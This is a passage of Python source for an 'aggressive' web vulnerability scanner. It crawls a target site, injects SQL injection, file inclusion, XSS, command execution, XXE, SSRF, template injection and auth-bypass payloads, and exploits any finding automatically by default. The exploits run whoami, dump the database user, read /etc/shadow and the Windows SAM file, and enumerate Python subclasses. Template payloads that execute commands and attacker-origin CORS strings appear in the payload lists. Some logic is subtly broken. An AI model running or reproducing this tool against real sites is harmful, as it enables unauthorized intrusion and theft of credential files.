                "{{''.__class__.__mro__[1].__subclasses__()}}", 
                "<#assign ex=\"freemarker.template.utility.Execute\"?new()> ${ ex(\"id\") }",
                "${T(java.lang.System).getenv()}", "#set($e=$e.getClass().forName('java.lang.Runtime'))$e.getRuntime().exec('id')",
                "{{config.items()}}", "{{ ''.__class__.__mro__[2].__subclasses__()[40]('/etc/passwd').read() }}"
            ],
            "idor": [
                "/user/1", "/admin/1", "/account/1", "/profile/1", "/document/1",
                "?id=1", "?user=1", "?account=1", "?document=1", "?file=1",
                "/api/user/1", "/api/admin/1", "/api/account/1", "/api/document/1",
                "/rest/user/1", "/rest/admin/1", "/rest/account/1", "/rest/document/1"
            ],
            "cors": [
                "Origin: http://evil.com", "Origin: null", "Origin: attacker.com",
                "Origin: http://localhost", "Origin: http://127.0.0.1", "Origin: https://attacker.com"
            ],
            "debug": [
                "/console", "/debug", "/phpinfo", "/info", "/status", 
                "/actuator", "/actuator/health", "/actuator/env", 
                "/.env", "/.git", "/.svn", "/.DS_Store", "/web.config",
                "/server-status", "/phpmyadmin", "/adminer", "/.well-known/security.txt"
            ]
        }
        
    def scan(self, url, depth=3, threads=10, aggression=3, auto_exploit=True):
        try:
            self.status_callback(f"🚀 Starting aggressive scan on {url} (Depth: {depth}, Threads: {threads}, Aggression: {aggression})")
            self.stats = defaultdict(int)
            self.visited = set()
            self.total_urls = 0
            self.processed_urls = 0
            self.reported_vulns.clear()
            
            # Start with base URL
            queue = deque([(url, 0)])
            self.visited.add(url)
            self.total_urls += 1
            
            with ThreadPoolExecutor(max_workers=threads) as executor:
                futures = []
                while queue:
                    if self.stop_event.is_set():
                        self.status_callback("⏸ Scan paused", "warning")
                        while self.stop_event.is_set():
                            time.sleep(0.5)
                        self.status_callback("▶️ Scan resumed", "success")
                            
                    current_url, current_depth = queue.popleft()
                    
                    # Process page
                    future = executor.submit(
                        self.process_page, 
                        current_url, 
                        current_depth, 
                        depth, 
                        queue, 
                        aggression, 
                        auto_exploit
                    )
                    futures.append(future)
                    
                    # Add new URLs to queue
                    if current_depth < depth:
                        try:
                            res = self.session.get(current_url, timeout=10)
                            soup = BeautifulSoup(res.text, 'html.parser')
                            links = {urljoin(current_url, a['href']) for a in soup.find_all('a', href=True) 
                                    if urlparse(urljoin(current_url, a['href'])).netloc == urlparse(url).netloc}
                            
                            for link in links:
                                with self.lock:
                                    if link not in self.visited:
                                        self.visited.add(link)
                                        queue.append((link, current_depth + 1))
                                        self.total_urls += 1
                                        self.stats_callback({"urls": self.total_urls})
                        except:
                            pass
                
                # Update progress as tasks complete
                for future in as_completed(futures):
                    self.processed_urls += 1
                    progress = min(100, int((self.processed_urls / max(1, self.total_urls)) * 100))
                    self.progress_callback(progress)
            
            if not self.stop_event.is_set():
                self.status_callback(f"✅ Scan completed! Found {self.stats['vulns']} vulnerabilities ({self.stats['critical']} critical)", "success")
        except Exception as e:
            self.status_callback(f"❌ Scan failed: {str(e)}", "error")
    
    def process_page(self, url, current_depth, max_depth, queue, aggression, auto_exploit):
        try:
            parsed = urlparse(url)
            if not parsed.scheme:
                url = "http://" + url
            
            # Get page content
            try:
                res = self.session.get(url, timeout=10)
                html = res.text
            except Exception as e:
                self.status_callback(f"⚠️ Failed to fetch {url}: {str(e)}", "warning")
                return
            
            # Check for critical vulnerabilities based on aggression level
            vulnerabilities = []
            
            # Always check these
            vulnerabilities.append(self.check_sqli(url, html))
            vulnerabilities.append(self.check_lfi(url))
            vulnerabilities.append(self.check_xss(url, html))
            vulnerabilities.append(self.check_rce(url))
            vulnerabilities.append(self.check_auth_bypass(url))
            
            # Additional checks for higher aggression
            if aggression >= 2:
                vulnerabilities.append(self.check_xxe(url, html))
                vulnerabilities.append(self.check_ssrf(url))
                vulnerabilities.append(self.check_open_redirect(url))
                vulnerabilities.append(self.check_idor(url))
            
            if aggression >= 3:
                vulnerabilities.append(self.check_ssti(url, html))
                vulnerabilities.append(self.check_cors(url))
            
            if aggression >= 4:
                vulnerabilities.append(self.check_debug(url))
                vulnerabilities.append(self.check_backups(url))
                vulnerabilities.append(self.check_apis(url))
            
            # Auto-exploit ALL vulnerabilities
            if auto_exploit:
                for vuln in vulnerabilities:
                    if vuln:
                        self.exploit_vulnerability(vuln)
            
            # Update stats
            with self.lock:
                self.stats['vulns'] += sum(1 for v in vulnerabilities if v)
                self.stats['critical'] += sum(1 for v in vulnerabilities if v and v.get('severity') == 'critical')
                self.stats_callback({
                    "urls": self.total_urls,
                    "vulns": self.stats['vulns'],
                    "critical": self.stats['critical'],
                    "exploits": self.stats['exploits']
                })
                
        except Exception as e:
            self.status_callback(f"⚠️ Error scanning {url}: {str(e)}", "warning")
    
    def check_sqli(self, url, html=None):
        """Check for SQL Injection vulnerabilities"""
        parsed = urlparse(url)
        if parsed.query:
            for param in parse_qs(parsed.query):
                for payload in self.payloads["sqli"]:
                    test_url = self.create_test_url(url, param, payload)
                    vuln_key = f"sqli_{param}_{payload}"
                    if vuln_key in self.reported_vulns:
                        continue
                    
                    try:
                        res = self.session.get(test_url, timeout=10)
                        
                        # Common SQL error patterns
                        sql_errors = [
                            "SQL syntax", "MySQL server", "syntax error", "unclosed quotation",
                            "ODBC Driver", "ORA-01756", "quoted string not properly terminated",
                            "unterminated quoted string", "SQL Server", "PostgreSQL", "SQLite",
                            "MariaDB", "syntax error at or near", "Warning: mysql_", 
                            "Microsoft OLE DB Provider", "Invalid SQL statement"
                        ]
                        
                        if any(error.lower() in res.text.lower() for error in sql_errors):
                            result = {
                                "type": "SQL Injection",
                                "severity": "critical",
                                "url": test_url,
                                "payload": payload,
                                "parameter": param,
                                "confidence": "High",
                                "evidence": self.get_evidence(html, res.text)
                            }
                            self.vuln_callback(result)
                            self.reported_vulns.add(vuln_key)
                            return result
                    except:
                        continue
        return None
    
    def check_lfi(self, url):
        """Check for Local File Inclusion vulnerabilities"""
        parsed = urlparse(url)
        if parsed.query:
            for param in parse_qs(parsed.query):
                if 'file' in param.lower() or 'page' in param.lower() or 'path' in param.lower():
                    for payload in self.payloads["lfi"]:
                        test_url = self.create_test_url(url, param, payload)
                        vuln_key = f"lfi_{param}_{payload}"
                        if vuln_key in self.reported_vulns:
                            continue
                        
                        try:
                            res = self.session.get(test_url, timeout=10)
                            
                            # Common LFI indicators
                            if ("root:x:" in res.text or "[extensions]" in res.text or 
                                "[fonts]" in res.text or "[file]" in res.text or 
                                "boot loader" in res.text or "[boot loader]" in res.text or
                                "Program Files" in res.text or "WinDir" in res.text):
                                result = {
                                    "type": "Local File Inclusion",
                                    "severity": "high",
                                    "url": test_url,
                                    "payload": payload,
                                    "parameter": param,
                                    "confidence": "High",
                                    "evidence": res.text[:500] + "..." if len(res.text) > 500 else res.text
                                }
                                self.vuln_callback(result)
                                self.reported_vulns.add(vuln_key)
                                return result
                        except:
                            continue
        return None
    
    def check_xss(self, url, html=None):
        """Check for Cross-Site Scripting vulnerabilities"""
        parsed = urlparse(url)
        if parsed.query:
            for param in parse_qs(parsed.query):
                for payload in self.payloads["xss"]:
                    test_url = self.create_test_url(url, param, payload)
                    vuln_key = f"xss_{param}_{payload}"
                    if vuln_key in self.reported_vulns:
                        continue
                    
                    try:
                        res = self.session.get(test_url, timeout=10)
                        
                        # Simple reflection check
                        if payload in res.text:
                            result = {
                                "type": "XSS",
                                "severity": "high",
                                "url": test_url,
                                "payload": payload,
                                "parameter": param,
                                "confidence": "Medium",
                                "evidence": self.get_evidence(html, res.text)
                            }
                            self.vuln_callback(result)
                            self.reported_vulns.add(vuln_key)
                            return result
                    except:
                        continue
        
        # Check forms if HTML is available
        if html:
            soup = BeautifulSoup(html, 'html.parser')
            for form in soup.find_all('form'):
                try:
                    action = form.get('action') or url
                    method = form.get('method', 'get').lower()
                    inputs = {i.get('name'): i.get('value', '') for i in form.find_all(['input', 'textarea'])}
                    
                    for payload in self.payloads["xss"]:
                        data = {k: payload for k in inputs}
                        vuln_key = f"xss_form_{action}_{payload}"
                        if vuln_key in self.reported_vulns:
                            continue
                        
                        if method == 'post':
                            res = self.session.post(action, data=data, timeout=10)
                        else:
                            res = self.session.get(action, params=data, timeout=10)
                            
                        if payload in res.text:
                            result = {
                                "type": "XSS",
                                "severity": "high",
                                "url": action,
                                "payload": payload,
                                "confidence": "Medium",
                                "evidence": self.get_evidence(html, res.text)
                            }
                            self.vuln_callback(result)
                            self.reported_vulns.add(vuln_key)
                            return result
                except:
                    continue
        return None
    
    def check_rce(self, url):
        """Check for Remote Code Execution vulnerabilities"""
        parsed = urlparse(url)
        if parsed.query:
            for param in parse_qs(parsed.query):
                if 'cmd' in param.lower() or 'command' in param.lower() or 'exec' in param.lower():
                    for payload in self.payloads["rce"]:
                        test_url = self.create_test_url(url, param, payload)
                        vuln_key = f"rce_{param}_{payload}"
                        if vuln_key in self.reported_vulns:
                            continue
                        
                        try:
                            res = self.session.get(test_url, timeout=10)
                            
                            # Common RCE indicators
                            if ("uid=" in res.text or "gid=" in res.text or "groups=" in res.text or 
                                "Microsoft Windows" in res.text or "inet addr" in res.text or 
                                "ping statistics" in res.text or "PING" in res.text or
                                "bytes from" in res.text):
                                result = {
                                    "type": "RCE",
                                    "severity": "critical",
                                    "url": test_url,
                                    "payload": payload,
                                    "parameter": param,
                                    "confidence": "High",
                                    "evidence": res.text[:500] + "..." if len(res.text) > 500 else res.text
                                }
                                self.vuln_callback(result)
                                self.reported_vulns.add(vuln_key)
                                return result
                        except:
                            continue
        return None
    
    def check_auth_bypass(self, url):
        """Check for Authentication Bypass vulnerabilities"""
        bypass_payloads = [
            "/.%2e/admin", "/..;/admin", "//admin/", "/admin..%2f", "/admin/%0a",
            "/admin/%0d", "/admin%00", "/admin%0a", "/admin%0d", "/admin..\\"
        ]
        
        bypass_headers = {
            "X-Original-URL": "/admin",
            "X-Rewrite-URL": "/admin",
            "X-Forwarded-For": "127.0.0.1",
            "X-Custom-IP-Authorization": "127.0.0.1",
            "Referer": "https://www.google.com/",
            "X-Forwarded-Host": "localhost"
        }
        
        # Test path bypasses
        for payload in bypass_payloads:
            test_url = urljoin(url, payload)
            vuln_key = f"authbypass_path_{test_url}"
            if vuln_key in self.reported_vulns:
                continue
            
            try:
                res = self.session.get(test_url, timeout=10)
                if res.status_code == 200 and ("admin" in res.text.lower() or "dashboard" in res.text.lower()):
                    result = {
                        "type": "Auth Bypass",
                        "severity": "critical",
                        "url": test_url,
                        "payload": payload,
                        "confidence": "High",
                        "evidence": f"Status: {res.status_code}, Title: {BeautifulSoup(res.text, 'html.parser').title.string if BeautifulSoup(res.text, 'html.parser').title else 'No title'}"
                    }
                    self.vuln_callback(result)
                    self.reported_vulns.add(vuln_key)
                    return result
            except:
                continue
        
        # Test header bypasses
        for header, value in bypass_headers.items():
            vuln_key = f"authbypass_header_{header}_{value}"
            if vuln_key in self.reported_vulns:
                continue
            
            try:
                headers = {header: value}
                res = self.session.get(url, headers=headers, timeout=10)
                if res.status_code == 200 and ("admin" in res.text.lower() or "dashboard" in res.text.lower()):
                    result = {
                        "type": "Auth Bypass",
                        "severity": "critical",
                        "url": url,
                        "payload": f"{header}: {value}",
                        "confidence": "High",
                        "evidence": f"Status: {res.status_code}, Title: {BeautifulSoup(res.text, 'html.parser').title.string if BeautifulSoup(res.text, 'html.parser').title else 'No title'}"
                    }
                    self.vuln_callback(result)
                    self.reported_vulns.add(vuln_key)
                    return result
            except:
                continue
        return None
    
    def check_xxe(self, url, html):
        """Check for XXE vulnerabilities"""
        parsed = urlparse(url)
        if parsed.query:
            for param in parse_qs(parsed.query):
                for payload in self.payloads["xxe"]:
                    test_url = self.create_test_url(url, param, payload)
                    vuln_key = f"xxe_{param}_{payload}"
                    if vuln_key in self.reported_vulns:
                        continue
                    
                    try:
                        headers = {'Content-Type': 'application/xml'}
                        res = self.session.post(test_url, data=payload, headers=headers, timeout=10)
                        
                        # Check for XXE indicators
                        if ("root:x:" in res.text or "[boot loader]" in res.text or 
                            "Microsoft Corporation" in res.text or "POSTFIX" in res.text or
                            "Program Files" in res.text or "WinDir" in res.text):
                            result = {
                                "type": "XXE",
                                "severity": "critical",
                                "url": test_url,
                                "payload": payload,
                                "parameter": param,
                                "confidence": "High",
                                "evidence": res.text[:500] + "..." if len(res.text) > 500 else res.text
                            }
                            self.vuln_callback(result)
                            self.reported_vulns.add(vuln_key)
                            return result
                    except:
                        continue
        return None
    
    def check_ssrf(self, url):
        """Check for Server Side Request Forgery vulnerabilities"""
        parsed = urlparse(url)
        if parsed.query:
            for param in parse_qs(parsed.query):
                if 'url' in param.lower() or 'image' in param.lower() or 'load' in param.lower():
                    for payload in self.payloads["ssrf"]:
                        test_url = self.create_test_url(url, param, payload)
                        vuln_key = f"ssrf_{param}_{payload}"
                        if vuln_key in self.reported_vulns:
                            continue
                        
                        try:
                            res = self.session.get(test_url, timeout=10)
                            
                            # Check for SSRF indicators
                            if ("AMAZON" in res.text.upper() or "EC2" in res.text or "instance-id" in res.text or 
                                "availability-zone" in res.text or "Windows IP Configuration" in res.text or 
                                "inet addr" in res.text or "localhost" in res.text or "127.0.0.1" in res.text):
                                result = {
                                    "type": "SSRF",
                                    "severity": "high",
                                    "url": test_url,
                                    "payload": payload,
                                    "parameter": param,
                                    "confidence": "Medium",
                                    "evidence": res.text[:500] + "..." if len(res.text) > 500 else res.text
                                }
                                self.vuln_callback(result)
                                self.reported_vulns.add(vuln_key)
                                return result
                        except:
                            continue
        return None
    
    def check_open_redirect(self, url):
        """Check for Open Redirect vulnerabilities"""
        parsed = urlparse(url)
        if parsed.query:
            for param in parse_qs(parsed.query):
                if 'url' in param.lower() or 'redirect' in param.lower() or 'next' in param.lower():
                    for payload in self.payloads["redirect"]:
                        test_url = self.create_test_url(url, param, payload)
                        vuln_key = f"redirect_{param}_{payload}"
                        if vuln_key in self.reported_vulns:
                            continue
                        
                        try:
                            res = self.session.get(test_url, allow_redirects=False, timeout=10)
                            
                            # Check for redirect
                            if 300 <= res.status_code < 400 and payload in res.headers.get('Location', ''):
                                result = {
                                    "type": "Open Redirect",
                                    "severity": "medium",
                                    "url": test_url,
                                    "payload": payload,
                                    "parameter": param,
                                    "confidence": "High",
                                    "evidence": f"Redirected to: {res.headers.get('Location')}"
                                }
                                self.vuln_callback(result)
                                self.reported_vulns.add(vuln_key)
                                return result
                        except:
                            continue
        return None
    
    def check_ssti(self, url, html):
        """Check for Server Side Template Injection"""
        parsed = urlparse(url)
        if parsed.query:
            for param in parse_qs(parsed.query):
                for payload in self.payloads["ssti"]:
                    test_url = self.create_test_url(url, param, payload)
                    vuln_key = f"ssti_{param}_{payload}"
                    if vuln_key in self.reported_vulns:
                        continue
                    
                    try:
                        res = self.session.get(test_url, timeout=10)
                        
                        # Check for SSTI indicators
                        if ("49" in res.text and payload in res.text) or "uid=" in res.text:
                            result = {
                                "type": "SSTI",
                                "severity": "critical",
                                "url": test_url,
                                "payload": payload,
                                "parameter": param,
                                "confidence": "Medium",
                                "evidence": res.text[:500] + "..." if len(res.text) > 500 else res.text
                            }
                            self.vuln_callback(result)
                            self.reported_vulns.add(vuln_key)
                            return result
                    except:
                        continue
        return None
    
    def check_idor(self, url):
        """Check for Insecure Direct Object References"""
        parsed = urlparse(url)
        if parsed.query:
            for param in parse_qs(parsed.query):
                if 'id' in param.lower() or 'user' in param.lower() or 'account' in param.lower():
                    original_value = parse_qs(parsed.query)[param][0]
                    for test_value in ["1", "2", "100", "admin", "test"]:
                        if test_value == original_value:
                            continue
                            
                        test_url = self.create_test_url(url, param, test_value)
                        vuln_key = f"idor_{param}_{test_value}"
                        if vuln_key in self.reported_vulns:
                            continue
                        
                        try:
                            res = self.session.get(test_url, timeout=10)
                            if res.status_code == 200 and "Access Denied" not in res.text:
                                result = {
                                    "type": "IDOR",
                                    "severity": "high",
                                    "url": test_url,
                                    "payload": test_value,
                                    "parameter": param,
                                    "confidence": "Medium",
                                    "evidence": f"Accessed resource with ID: {test_value}"
                                }
                                self.vuln_callback(result)
                                self.reported_vulns.add(vuln_key)
                                return result
                        except:
                            continue
        return None
    
    def check_cors(self, url):
        """Check for Misconfigured CORS"""
        for origin in self.payloads["cors"]:
            vuln_key = f"cors_{url}_{origin}"
            if vuln_key in self.reported_vulns:
                continue
            
            try:
                headers = {"Origin": origin.split(": ")[1]}
                res = self.session.get(url, headers=headers, timeout=10)
                
                # Check if CORS is allowed
                if "Access-Control-Allow-Origin" in res.headers:
                    if res.headers["Access-Control-Allow-Origin"] == "*" or origin in res.headers["Access-Control-Allow-Origin"]:
                        result = {
                            "type": "CORS Misconfiguration",
                            "severity": "medium",
                            "url": url,
                            "payload": origin,
                            "confidence": "High",
                            "evidence": f"Access-Control-Allow-Origin: {res.headers['Access-Control-Allow-Origin']}"
                        }
                        self.vuln_callback(result)
                        self.reported_vulns.add(vuln_key)
                        return result
            except:
                continue
        return None
    
    def check_debug(self, url):
        """Check for Debug Endpoints"""
        base_url = urlparse(url).scheme + "://" + urlparse(url).netloc
        for endpoint in self.payloads["debug"]:
            test_url = urljoin(base_url, endpoint)
            vuln_key = f"debug_{test_url}"
            if vuln_key in self.reported_vulns:
                continue
            
            try:
                res = self.session.get(test_url, timeout=10)
                if res.status_code == 200 and ("PHP Version" in res.text or "Environment Variables" in res.text or 
                                             "Debug Console" in res.text or "Actuator" in res.text):
                    result = {
                        "type": "Debug Endpoint",
                        "severity": "high",
                        "url": test_url,
                        "payload": endpoint,
                        "confidence": "High",
                        "evidence": f"Status: {res.status_code}, Content: {res.text[:100]}..."
                    }
                    self.vuln_callback(result)
                    self.reported_vulns.add(vuln_key)
                    return result
            except:
                continue
        return None
    
    def check_backups(self, url):
        """Check for Backup Files"""
        parsed = urlparse(url)
        path = parsed.path
        if not path or path == "/":
            return None
            
        backup_extensions = [".bak", ".old", ".backup", ".swp", ".swo", "~", ".tmp", ".temp"]
        for ext in backup_extensions:
            test_url = urljoin(url, path + ext)
            vuln_key = f"backup_{test_url}"
            if vuln_key in self.reported_vulns:
                continue
            
            try:
                res = self.session.get(test_url, timeout=10)
                if res.status_code == 200 and ("root:" in res.text or "<html" in res.text or 
                                              "<?php" in res.text or "config" in res.text):
                    result = {
                        "type": "Backup File",
                        "severity": "medium",
                        "url": test_url,
                        "payload": ext,
                        "confidence": "Medium",
                        "evidence": f"Status: {res.status_code}, Content: {res.text[:100]}..."
                    }
                    self.vuln_callback(result)
                    self.reported_vulns.add(vuln_key)
                    return result
            except:
                continue
        return None
    
    def check_apis(self, url):
        """Check for API Endpoints"""
        api_endpoints = ["/api", "/graphql", "/rest", "/v1", "/v2", "/swagger", "/openapi"]
        base_url = urlparse(url).scheme + "://" + urlparse(url).netloc
        for endpoint in api_endpoints:
            test_url = urljoin(base_url, endpoint)
            vuln_key = f"api_{test_url}"
            if vuln_key in self.reported_vulns:
                continue
            
            try:
                res = self.session.get(test_url, timeout=10)
                if res.status_code == 200 and ("swagger" in res.text or "openapi" in res.text or 
                                             "GraphQL" in res.text or "API" in res.text):
                    result = {
                        "type": "API Endpoint",
                        "severity": "low",
                        "url": test_url,
                        "payload": endpoint,
                        "confidence": "High",
                        "evidence": f"Status: {res.status_code}, Content: {res.text[:100]}..."
                    }
                    self.vuln_callback(result)
                    self.reported_vulns.add(vuln_key)
                    return result
            except:
                continue
        return None
    
    def exploit_vulnerability(self, vuln):
        """Auto-exploit identified vulnerability"""
        try:
            if vuln['type'] == 'RCE':
                self.exploit_rce(vuln)
            elif vuln['type'] == 'SQL Injection':
                self.exploit_sqli(vuln)
            elif vuln['type'] == 'LFI':
                self.exploit_lfi(vuln)
            elif vuln['type'] == 'XXE':
                self.exploit_xxe(vuln)
            elif vuln['type'] == 'SSTI':
                self.exploit_ssti(vuln)
            elif vuln['type'] == 'IDOR':
                self.exploit_idor(vuln)
            
            with self.lock:
                self.stats['exploits'] += 1
                self.stats_callback({
                    "urls": self.total_urls,
                    "vulns": self.stats['vulns'],
                    "critical": self.stats['critical'],
                    "exploits": self.stats['exploits']
                })
        except Exception as e:
            self.status_callback(f"⚠️ Exploit failed for {vuln['type']} at {vuln['url']}: {str(e)}", "warning")
    
    def exploit_rce(self, vuln):
        """Exploit RCE vulnerability"""
        command = "whoami" if "windows" not in vuln['evidence'].lower() else "whoami"
        payload = f"{vuln['payload']} {command}"
        test_url = self.create_test_url(vuln['url'], vuln['parameter'], payload)
        
        try:
            res = self.session.get(test_url, timeout=10)
            output = res.text.split('\n')[0].strip()
            result = {
                "vulnerability": "RCE",
                "status": "success",
                "url": test_url,
                "payload": payload,
                "command": command,
                "output": output,
                "confidence": "High"
            }
            self.exploit_callback(result)
            return result
        except Exception as e:
            result = {
                "vulnerability": "RCE",
                "status": "failed",
                "url": test_url,
                "payload": payload,
                "command": command,
                "output": str(e),
                "confidence": "High"
            }
            self.exploit_callback(result)
            return result
    
    def exploit_sqli(self, vuln):
        """Exploit SQL Injection vulnerability"""
        payload = vuln['payload'].replace("-- -", "") + " UNION SELECT NULL,CONCAT(user(),0x3a,database())-- -"
        test_url = self.create_test_url(vuln['url'], vuln['parameter'], payload)
        
        try:
            res = self.session.get(test_url, timeout=10)
            result = {
                "vulnerability": "SQL Injection",
                "status": "success",
                "url": test_url,
                "payload": payload,
                "output": res.text[:500] + "..." if len(res.text) > 500 else res.text,
                "confidence": "Medium"
            }
            self.exploit_callback(result)
            return result
        except Exception as e:
            result = {
                "vulnerability": "SQL Injection",
                "status": "failed",
                "url": test_url,
                "payload": payload,
                "output": str(e),
                "confidence": "Medium"
            }
            self.exploit_callback(result)
            return result
    
    def exploit_lfi(self, vuln):
        """Exploit LFI vulnerability"""
        payload = vuln['payload'].replace("etc/passwd", "etc/shadow").replace("win.ini", "windows/repair/sam")
        test_url = self.create_test_url(vuln['url'], vuln['parameter'], payload)
        
        try:
            res = self.session.get(test_url, timeout=10)
            result = {
                "vulnerability": "LFI",
                "status": "success" if "root:" in res.text or "SAM" in res.text else "partial",
                "url": test_url,
                "payload": payload,
                "output": res.text[:500] + "..." if len(res.text) > 500 else res.text,
                "confidence": "High"
            }
            self.exploit_callback(result)
            return result
        except Exception as e:
            result = {
                "vulnerability": "LFI",
                "status": "failed",
                "url": test_url,
                "payload": payload,
                "output": str(e),
                "confidence": "High"
            }
            self.exploit_callback(result)
            return result
    
    def exploit_xxe(self, vuln):
        """Exploit XXE vulnerability"""
        payload = vuln['payload'].replace("file:///etc/passwd", "file:///etc/shadow")
        test_url = vuln['url']
        
        try:
            headers = {'Content-Type': 'application/xml'}
            res = self.session.post(test_url, data=payload, headers=headers, timeout=10)
            result = {
                "vulnerability": "XXE",
                "status": "success" if "root:" in res.text else "partial",
                "url": test_url,
                "payload": payload,
                "output": res.text[:500] + "..." if len(res.text) > 500 else res.text,
                "confidence": "High"
            }
            self.exploit_callback(result)
            return result
        except Exception as e:
            result = {
                "vulnerability": "XXE",
                "status": "failed",
                "url": test_url,
                "payload": payload,
                "output": str(e),
                "confidence": "High"
            }
            self.exploit_callback(result)
            return result
    
    def exploit_ssti(self, vuln):
        """Exploit SSTI vulnerability"""
        payload = vuln['payload'].replace("{{7*7}}", "{{''.__class__.__mro__[1].__subclasses__()}}")
        test_url = self.create_test_url(vuln['url'], vuln['parameter'], payload)
        
        try:
            res = self.session.get(test_url, timeout=10)
            result = {
                "vulnerability": "SSTI",
                "status": "success" if "subclasses" in res.text else "partial",
                "url": test_url,
                "payload": payload,
                "output": res.text[:500] + "..." if len(res.text) > 500 else res.text,
                "confidence": "Medium"
            }
            self.exploit_callback(result)
            return result
        except Exception as e:
            result = {
                "vulnerability": "SSTI",
                "status": "failed",
                "url": test_url,
                "payload": payload,
                "output": str(e),
                "confidence": "Medium"
            }
            self.exploit_callback(result)
            return result
    
    def exploit_idor(self, vuln):
        """Exploit IDOR vulnerability"""
        test_url = vuln['url']
        
        try:
            res = self.session.get(test_url, timeout=10)
            result = {
                "vulnerability": "IDOR",
                "status": "success",
                "url": test_url,
                "payload": vuln['payload'],
                "output": f"Accessed resource with ID: {vuln['payload']}",
                "confidence": "Medium"
            }
            self.exploit_callback(result)
            return result
        except Exception as e:
            result = {
                "vulnerability": "IDOR",
                "status": "failed",
                "url": test_url,
                "payload": vuln['payload'],
                "output": str(e),
                "confidence": "Medium"
            }
            self.exploit_callback(result)
            return result
    
    def create_test_url(self, url, param, payload):
        """Create test URL with payload injection"""
        parsed = urlparse(url)
        query = parse_qs(parsed.query)
        query[param] = [payload]
        new_query = urlencode(query, doseq=True)
        return parsed._replace(query=new_query).geturl()
    
    def get_evidence(self, original, modified):
        """Get evidence of vulnerability by comparing original and modified responses"""
        if not original or not modified:
            return ""
        
        # Simple diff - find first 100 characters of difference
        for i in range(min(len(original), len(modified))):
            if original[i] != modified[i]:
                return modified[max(0, i-50):i+150]
        
        return modified[:200]

# ========== 🚀 MAIN EXECUTION ==========
if __name__ == "__main__":
    root = tk.Tk()
    app = ScannerUI(root)
    root.mainloop()
